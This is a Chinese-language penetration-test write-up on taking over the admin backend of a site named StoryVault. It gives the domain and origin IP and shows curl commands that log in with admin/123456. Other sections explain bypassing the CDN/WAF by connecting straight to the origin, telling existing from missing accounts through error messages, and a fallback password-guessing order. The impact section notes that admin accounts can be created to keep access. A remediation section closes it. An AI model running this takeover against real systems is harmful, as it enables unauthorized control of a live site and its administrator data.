# StoryVault 管理后台 /backs 弱口令（admin/123456）→ 超管接管

## 前置条件

- 能解析到站点源站（本次 www.storyvault.vip → 121.127.233.138），直连时需把 Host/SNI 都设成真实域名。
- 后台为 JSON 响应风格：`{"code":..., "msg":..., "data":..., "time":...}`。
- 无 2FA、无图形验证码、无失败锁定（同一组口令可反复登录）。
- 只需弱口令，不需要任何前置权限。

## 指纹 / 暴露面

| 位置 | 特征 |
|---|---|
| 登录页 | `/backs/login/index.html` |
| 登录接口 | `POST /backs/login/doLogin`（form-urlencoded，字段 `username` / `password`） |
| 后台首页 | `/backs/dashboard/index`，标题 `StoryVault - 管理后台`（约 27KB） |
| 管理员管理 | `/backs/admin/index`，加 `?_json=1` 直接返回 JSON 列表 |
| 角色权限 | `/backs/role/index`，加 `?_json=1` 返回角色与权限 |
| 管理员保存 | `POST /backs/backs/save`（新建/编辑管理员） |

## 复现

```bash
IP=121.127.233.138
H=www.storyvault.vip
C=/tmp/sv.cookie

# 1) 认证：弱口令 admin/123456
curl -sk --noproxy '*' --resolve $H:443:$IP -c $C \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=admin&password=123456' \
  "https://$H/backs/login/doLogin"
# 期望：HTTP 200
#       {"code":200,"msg":"登录成功","data":[],"time":...}
#       Set-Cookie: PHPSESSID=<REDACTED>; expires=<+7d>; path=/; HttpOnly

# 2) 认证态验证：必须带 cookie 复访受保护页
curl -sk --noproxy '*' --resolve $H:443:$IP -b $C \
  -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://$H/backs/dashboard/index"
# 期望：200 27244

# 3) 管理员列表（真实业务数据回读）
curl -sk --noproxy '*' --resolve $H:443:$IP -b $C \
  "https://$H/backs/admin/index?_json=1"
# 期望：{"code":200,"msg":"success","data":{"list":[
#         {"id":1,"username":"admin","role_id":1,"is_super":1}, ... ]}}

# 4) 角色与权限
curl -sk --noproxy '*' --resolve $H:443:$IP -b $C \
  "https://$H/backs/role/index?_json=1"
# 期望：role_id=1 超管（permissions all）、role_id=2 客服管理员
```

## 判据

1. **成功信号**：登录接口 body 为 `{"code":200,"msg":"登录成功"}`，并且响应带新的 `Set-Cookie: PHPSESSID=...`（本次有效期 7 天）。
2. **必须二次确认**：带该 cookie 访问 `/backs/dashboard/index` 得到 200 + 约 27KB 页面，才算真正拿到后台权限。只看登录返回或看是否下发 cookie 容易误判。
3. **账号存在性判据**（服务端区分文案，可直接枚举）：
   - `{"code":400,"msg":"账号不存在"}` → 账号不存在
   - `{"code":400,"msg":"密码错误"}` → 账号存在、口令错
4. **会话对照**：把历史抓到的 PHPSESSID 拿来访问 dashboard，全部 302 → `/backs/login/index.html`，说明成功来自本次口令而不是会话残留。

## 失败时的常见原因

- **走 CDN / WAF 被拦**：必须用 `--resolve <域名>:443:<源站IP>` + `--noproxy '*'`，否则可能拿到 403/验证码/非源站内容。
- **Host / SNI 不对**：部分部署按 Host 区分站点，`curl --resolve` 时 URL 里必须写真实域名而不是 IP。
- **沿用旧会话**：旧 PHPSESSID 已失效，会 302 回登录页；必须重新走一次 doLogin。
- **口令被轮换**：同产品历史口令 `admin/admin123` 在当前时点返回「密码错误」，说明口令会变。先确认账号存在，再按 `123456` / `admin888` / `admin@123` 顺序少量尝试（每次独立会话，控制次数）。
- **把 302/登录页当成成功或失败**：以 dashboard 200 + 正文标题为准。

## 影响面

- 超管会话可读取后台管理员列表（含 `is_super=1`）与角色权限表。
- 可调用 `POST /backs/backs/save` 新建/编辑管理员 → 可自建持久管理员账号、维持访问。
- 本次仅做读取验证，**未修改/未重置任何生产口令**。

## 处置建议

- 立即修改 admin 口令并强制复杂密码策略；启用登录失败锁定与验证码。
- 限制 `/backs` 入口来源 IP；审计是否存在未知管理员（本次列表中出现了一个非默认命名的超管账号，疑似此前审计遗留，需人工确认）。
- 排查历史上是否有他人以该口令登录（会话有效期 7 天）。
